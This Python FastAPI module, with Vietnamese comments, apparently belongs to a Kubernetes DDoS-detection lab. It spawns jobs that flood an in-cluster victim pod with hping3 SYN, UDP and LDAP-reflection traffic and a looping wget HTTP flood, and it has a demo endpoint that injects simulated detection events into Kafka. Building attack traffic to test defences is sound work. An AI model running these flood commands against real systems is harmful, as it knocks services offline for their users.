"""
Attack control — launch K8s Job để chạy hping3 từ attacker pod sang victim-svc.

Đơn giản: spawn Job với image hping3, args tùy theo attack type. Backend trả
job_id để UI poll status. Sau timeout job tự terminate.
"""
from __future__ import annotations

import json
import os
import subprocess
import time
import uuid
from typing import Any, Optional

from fastapi import APIRouter, HTTPException
from pydantic import BaseModel, Field

router = APIRouter(prefix="/attack", tags=["attack"])


def _ctx_args() -> list[str]:
    ctx = os.environ.get("KUBE_CONTEXT", "")
    return ["--context", ctx] if ctx else []

ATTACKS = {
    "syn_flood": {
        "label":  "SYN Flood",
        "cmd":    ["hping3", "--syn", "-p", "80", "--flood", "victim-svc"],
        "desc":   "TCP SYN flood toàn lực (--flood) tới victim-svc:80",
    },
    "udp_flood": {
        "label":  "UDP Flood",
        "cmd":    ["hping3", "--udp", "-p", "53", "--flood", "victim-svc"],
        "desc":   "UDP flood --flood tới victim-svc:53 (mô phỏng DNS amp)",
    },
    "ldap_reflection": {
        "label":  "LDAP reflection",
        "cmd":    ["hping3", "--udp", "-s", "389", "-k", "-p", "40000", "-d", "1200", "--flood", "victim-svc"],
        "desc":   "Large UDP responses from source port 389 (reflected LDAP traffic seen at the victim)",
    },
    "http_flood": {
        "label":  "HTTP Flood (wrk)",
        "cmd":    ["sh", "-c", "while true; do wget -q -O- http://victim-svc/ > /dev/null & done"],
        "desc":   "HTTP request flood (Tier 4 WebDDoS)",
    },
}


def _victim_ip() -> str:
    p = subprocess.run(
        ["kubectl"] + _ctx_args() + ["-n", "onap-cnf", "get", "pods", "-l", "app=victim",
         "-o", r'jsonpath={range .items[*]}{.metadata.deletionTimestamp}|{.status.podIP}{"\n"}{end}'],
        capture_output=True, text=True, timeout=10,
    )
    for line in p.stdout.splitlines():
        deleting, _, ip = line.partition("|")
        if not deleting and ip:
            return ip
    return "victim-svc"


class LaunchReq(BaseModel):
    type:       str   = Field(..., description=f"One of {list(ATTACKS)}")
    duration_s: int   = Field(15, ge=3, le=120)


@router.get("/types", summary="List attack types khả dụng")
def types() -> dict[str, Any]:
    return {"attacks": {k: {"label": v["label"], "desc": v["desc"]} for k, v in ATTACKS.items()}}


@router.post("/simulate", summary="Inject fake AI event (demo mode — bypass scapy drop issue trên k3s)")
def simulate(predicted_class: str = "Syn", confidence: float = 0.9) -> dict[str, Any]:
    """Publish fake event vào Kafka ai.detections để demo full pipeline glow.
    Dùng khi sidecar scapy collector trên k3s drop packets không detect được attack."""
    import httpx, uuid
    bridge = os.environ.get("KAFKA_BRIDGE_URL", "http://10.152.183.114:8080")
    cls_to_cnf = {
        "Syn": "cnf-scrubber", "UDP": "cnf-scrubber", "LDAP": "cnf-scrubber",
        "MSSQL": "cnf-scrubber", "NetBIOS": "cnf-scrubber", "Portmap": "cnf-scrubber",
        "UDPLag": "cnf-blackhole",
    }
    tier = 4 if predicted_class == "UDPLag" else (3 if predicted_class in cls_to_cnf else 0)
    cnf = cls_to_cnf.get(predicted_class)
    ev_id = f"sim-{predicted_class.lower()}-{int(time.time())}"
    payload = {
        "records": [{
            "key": "demo-simulate",
            "value": {
                "event_id":        ev_id,
                "timestamp_utc":   time.strftime("%Y-%m-%dT%H:%M:%S+00:00", time.gmtime()),
                "source_event_id": f"sim-{uuid.uuid4()}",
                "source_name":     "demo-simulator",
                "schema_version":  "1.0",
                "model_version":   "xgb_day2_v11",
                "detection": {
                    "predicted_class": predicted_class,
                    "confidence":      confidence,
                    "class_probs":     {predicted_class: confidence, "BENIGN": 1 - confidence},
                    "tier":            tier,
                    "cnf_profile":     cnf,
                    "action":          "MITIGATE" if tier == 3 else ("ISOLATE" if tier == 4 else "MONITOR"),
                    "inference_ms":    35,
                },
                "victim_meta":  {"top_proto": "TCP", "top_dport": 80, "total_packets": 12000},
                "features_in":  {},
            }
        }]
    }
    try:
        r = httpx.post(f"{bridge}/topics/ai.detections", json=payload, timeout=8,
                       headers={"Content-Type": "application/vnd.kafka.json.v2+json"})
        if r.status_code != 200:
            raise HTTPException(500, f"Bridge POST fail HTTP {r.status_code}: {r.text[:200]}")
        return {"ok": True, "event_id": ev_id, "predicted_class": predicted_class, "tier": tier, "cnf": cnf, "kafka_offset": r.json().get("offsets")}
    except httpx.RequestError as e:
        raise HTTPException(500, f"Bridge unreachable: {e}")


@router.post("/launch", summary="Spawn K8s Job hping3 attacker → victim-svc")
def launch(req: LaunchReq) -> dict[str, Any]:
    if req.type not in ATTACKS:
        raise HTTPException(400, f"unknown attack type {req.type}")
    cfg = ATTACKS[req.type]
    job_id = f"atk-{req.type.replace('_','-')}-{int(time.time())}"

    # Target the victim pod IP directly: victim-svc only exposes 80/TCP, so UDP
    # floods sent to the Service IP are dropped by kube-proxy before reaching the pod.
    target = _victim_ip()
    cmd = [target if c == "victim-svc" else c for c in cfg["cmd"]]
    inner_cmd = " ".join(json.dumps(c) for c in cmd)
    full_cmd  = f"timeout {req.duration_s} {inner_cmd} ; echo done"

    manifest = {
        "apiVersion": "batch/v1",
        "kind": "Job",
        "metadata": {
            "name": job_id,
            "namespace": "onap-cnf",
            "labels": {
                "app": "attacker-job",
                "pad-onap/attack-type": req.type,
            },
        },
        "spec": {
            "ttlSecondsAfterFinished": 60,
            "backoffLimit": 0,
            "template": {
                "metadata": {"labels": {"app": "attacker-job", "pad-onap/attack-type": req.type}},
                "spec": {
                    "restartPolicy": "Never",
                    "containers": [{
                        "name": "atk",
                        "image": "utkudarilmaz/hping3:latest",
                        "imagePullPolicy": "IfNotPresent",
                        "command": ["sh", "-c", full_cmd],
                        "securityContext": {"capabilities": {"add": ["NET_RAW"]}},
                        "resources": {
                            "requests": {"cpu": "100m", "memory": "64Mi"},
                            "limits":   {"cpu": "2",    "memory": "256Mi"},
                        },
                    }],
                },
            },
        },
    }

    p = subprocess.run(
        ["kubectl"] + _ctx_args() + ["apply", "-f", "-"],
        input=json.dumps(manifest), text=True, capture_output=True, timeout=15,
    )
    if p.returncode != 0:
        raise HTTPException(500, f"kubectl apply failed: {p.stderr[:200]}")

    return {"job_id": job_id, "type": req.type, "duration_s": req.duration_s, "ns": "onap-cnf", "target": target}


@router.get("/status/{job_id}", summary="Job status")
def status(job_id: str) -> dict[str, Any]:
    p = subprocess.run(
        ["kubectl"] + _ctx_args() + ["-n", "onap-cnf", "get", "job", job_id, "-o", "json"],
        capture_output=True, text=True, timeout=10,
    )
    if p.returncode != 0:
        return {"job_id": job_id, "exists": False}
    data = json.loads(p.stdout)
    s = data.get("status", {})
    return {
        "job_id": job_id,
        "exists": True,
        "active":     s.get("active", 0),
        "succeeded":  s.get("succeeded", 0),
        "failed":     s.get("failed", 0),
        "start_time": s.get("startTime"),
        "completion_time": s.get("completionTime"),
    }
